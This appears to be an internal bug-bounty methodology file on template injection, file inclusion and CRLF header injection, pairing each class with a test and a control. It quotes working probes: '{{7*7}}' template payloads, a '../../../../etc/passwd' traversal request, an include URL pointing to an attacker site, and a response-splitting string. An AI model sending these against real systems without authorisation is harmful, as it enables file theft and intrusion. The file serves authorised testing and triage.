# The injection family - SSTI, LFI and RFI, header injection: the requests that worked, the test that closes them

One file for the three classes that share a shape: a value the caller controls arrives in a context the developer did not
think of as code. SSTI is the template engine, LFI and RFI are the filesystem call, header injection is the response
boundary. Read this before the first request on any route that renders, includes or reflects. The technique rows are
`C56`, `C57`, `C58` and `C54` on the class axis; this file is the request, the control and the verdict.

**Ids here are local to this file** (`INJ-1` onwards) and do not consume the class-axis `C` space. Nothing here was sent to
a target: every Shape cell is quoted from a stored capture, and `Tested against` stays blank until a lane measures one.

## 1. The falsifier: what closes each of the three

**SSTI closes on a rendering that treats the value as data.** Send an arithmetic expression the engine must evaluate if it
is reading the value as a template - `{{7*7}}` on Twig and Jinja, `${7*7}` on others - and compare the rendered output
with the literal. `49` where `{{7*7}}` was typed is the engine evaluating; the literal coming back is the value being
escaped as data, and that endpoint closes for this class. One engine's delimiters are not the test for another's, so the
probe is chosen from the engine the response or the bundle names, not from a list.

**LFI closes on a path that cannot leave its base.** Ask for a file that must exist outside the base with a traversal the
route would accept (`../`), and ask for a file that exists inside it in the same call. The inside file answering and the
outside file answering with the same 200 is a closed route only if the outside answer is the same size and type as a
missing-file error; the published control in `INJ-3` is the honest form - a real document beside the traversal attempt.

**RFI closes on the runtime's own configuration.** The include only reaches a URL when the option is on, and the option is
off by default; `INJ-4` is the manual's sentence. An RFI report needs the option's state established from the target, not
assumed from the class.

**Header injection closes on the response the server actually builds.** A value reflected in a header with the CRLF
neutralised is closed; the test is whether a second header appears in the response, not whether the value is reflected.

## 2. The requests that worked

| ID | Primitive | Class | Precondition it needs | Shape, where the source gives one | Provenance | Source | Tested against | Result |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| INJ-1 | A name field is rendered by the template engine, so the value is evaluated | ssti / template engine | A form whose value reaches a template render rather than a data slot: registration, profile, an email body, a PDF | [A: X56 "{{7*7}}" captures/x56-katrinasec-ssti.md] in the registration name field came back as `49`, which is the engine evaluating. The control is the same form with a plain string, which comes back as typed. The same value in a field that renders escaped is the negative control | F | X56 O 2026-04-25 | - | - |
| INJ-2 | The filter inspects the raw template text, and the engine decodes escapes before evaluation | ssti / filter bypass | An SSTI filter that blocks words in the raw text rather than the parsed tree, on Jinja2 or Twig | The body that reaches the render: [A: X57 "-d '{\"label\":\"{{7*7}}\"}'" captures/x57-hotwater-jinja-ssti.md] answered `49`; the blocked words are then written as Python hex escapes, which the engine decodes after the filter has looked. A lab, not a live programme | F | X57 O 2026-10-26 (lab) | - | - |
| INJ-3 | The download route prepends a base directory and never checks the result | lfi / file read | A download or preview route that takes a filename, with a real document on the same route as the control | [A: X58 "GET /files/download?file=../../../../etc/passwd HTTP/1.1" captures/x58-modernpentest-lfi.md] returned the password file, beside the documented `catalog.pdf` fetch that returns the real document. The control is what makes the traversal a finding rather than a broken parameter | F | X58 O (undated page), X116 O 2025-07-28 | - | - |
| INJ-4 | The include takes a URL only because the runtime was configured to allow it | rfi / php include | A PHP include or require that takes a caller-controlled path, and the runtime option that makes URL wrappers reachable from it | The page prints the request that reaches the include with a caller-supplied URL: [A: X119 "http://vulnerable_host/vuln_page.php?file=http://attacker_site/malicous_page" captures/wstg-inpv-11-2-remote-file-inclusion.md] and the manual states the dependency - [A: X59 "This setting requires allow_url_fopen to be on." captures/x59-php-allow-url-include.md] - and the option's own default is off. The row is the state to establish on the target before an RFI claim is written | D | X119 V (living doc, fetched 2026-12-10), X59 V (living doc) | - | - |
| INJ-5 | A header value carrying CRLF is rebuilt into the response | injection / header | A value reflected into a response header without neutralising CRLF, upstream of a cache or a client that reads the second header | The page prints the value a caller puts in the interface parameter and the answer it produces: [A: X120 "advanced%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2035%0d%0a%0d%0a<html>Sorry,%20System%20Down</html>" captures/wstg-inpv-15-http-splitting.md] The neighbouring class is named by the other source: [A: X18 "This technique is often known as response splitting" captures/x18-ps-crlf-desync.md] The row is the reading order - find the reflected header, then test whether a second header appears | D | X120 V (living doc, fetched 2026-12-10), X18 V 2026-08-05 | - | - |

## 3. What separated the paid report from the unpaid ones

**The three classes in this file are not paid alike, and the difference is the impact, not the class.** Path traversal
pays in 86 of its disclosed reports (`X70`); SQL injection in 58 of 1,660 (`X66`); template injection is rarer still in
the record. The pattern behind that is the third test in every falsifier above: an arithmetic result is a proof of
evaluation, and a file read is an impact. `INJ-1` is the shape that pays because the same render that answered `49` can
answer with the shell, and the writeup's next request is the exec filter, not a second arithmetic payload.

**What the paid ones had.** A named object at the end of the chain - a shell, a file, a credential - and a control that
showed the route worked without the payload. `INJ-3` is the cheapest example in the estate: one document fetched
normally, one traversal, and the pair is the report.

**What the unpaid ones look like.** A reflected value with no second header, a template delimiter that came back as typed,
an include that only works if the runtime was configured to allow it (`INJ-4`). Each of those is a report on a
precondition nobody established, which is the shape our own record shows being closed on significance clauses
(`_knowledge/from-finding-to-paid/TRIAGE.md` section 7).

**What the sources do not settle.** `X57` is a lab and `X58` is undated, so two of the three F rows are weaker evidence
than a disclosed programme report. The aggregate for template injection is not in the register at all, so this file does
not quote one. Said here rather than smoothed over: this is the thinnest class file of the set on purpose.

## 4. Reach on a stack we have already mapped (rule 71)

| Where the value arrives | Rows on our stacks that reach it | The first request on a mapped target | What the answer tells you | Tested against |
| --- | --- | --- | --- | --- |
| A template render | hybris-platform 11 (evaluate a caller-chosen expression on the form validator), hybris-platform 19 (script in the Swagger UI page), mattermost 83 (HTML rendered through text/template) | The field the row names, with the engine's own arithmetic probe and a plain string beside it | `49` is the engine; the literal is data. The engine named in the response picks the next payload, not a list | - |
| A filesystem path | mattermost 82 (a path from the request joined onto a base directory), wordpress 52 (upload whose type and path are decided by the caller), hybris-platform 9 (traversal to a console) | A file that must exist inside the base, then the traversal, on the same route and the same session | Both 200 with different bodies is the read; a uniform 404 closes the route; a 500 names the call | - |
| An include that takes a URL | the platform's own expression route (`hybris-platform 11`) and the PHP estate (`wordpress` rows 49 to 54) | The include parameter with an internal file, then with a URL to your listener | A hit on the listener is RFI; no hit with a working internal include is LFI only, and the class is closed for RFI by configuration | - |

## 5. What this file does not hold

- **No measured header-injection shape.** `INJ-5` is a reading order; the estate holds no capture of a response-splitting
  report with a request in it.
- **No template-injection aggregate.** No register page carries one.
- **Nothing measured on a target we hold: 0 of 5 rows.** Read at b61f1b43 on 2026-12-09: none of the 23 attempt files under
  `programmes/*/attempts/` carries a template, path or include arm, and no finding or report in the estate holds a capture of
  one. Three rows are `F`; the first test needs a route that renders a caller's value or includes a path, and no run on the
  estate has reached one. The nearest run is the superdrug voucher lookup, which answered every syntax-bearing value as an
  unknown code: that is a bound parameter and it belongs to `SQLI`, not here.

<!-- knowledge-class-axis:begin - generated by scripts/knowledge-class-axis.py from _knowledge/classes/PRIMITIVES.md; do not edit -->
## 6. The class-axis rows for this family

The axis holds 4 rows for this class. Generated from `_knowledge/classes/PRIMITIVES.md` so a lane
does not have to know the axis to find them; the sections above teach how to work them, and each
row's own `Tested against` cell says what has been measured on it.

- `C54` - rce / expression evaluation - The endpoint lets the caller choose the evaluation language, then evaluates what it is given
- `C56` - ssti / template engine - A blacklist over the template text, and an engine that decodes escapes before it evaluates
- `C57` - lfi / file read - The download route prepends a base directory and never canonicalises the result
- `C58` - rfi / php include - The include takes a URL because the runtime was configured to allow it

<!-- knowledge-class-axis:end -->
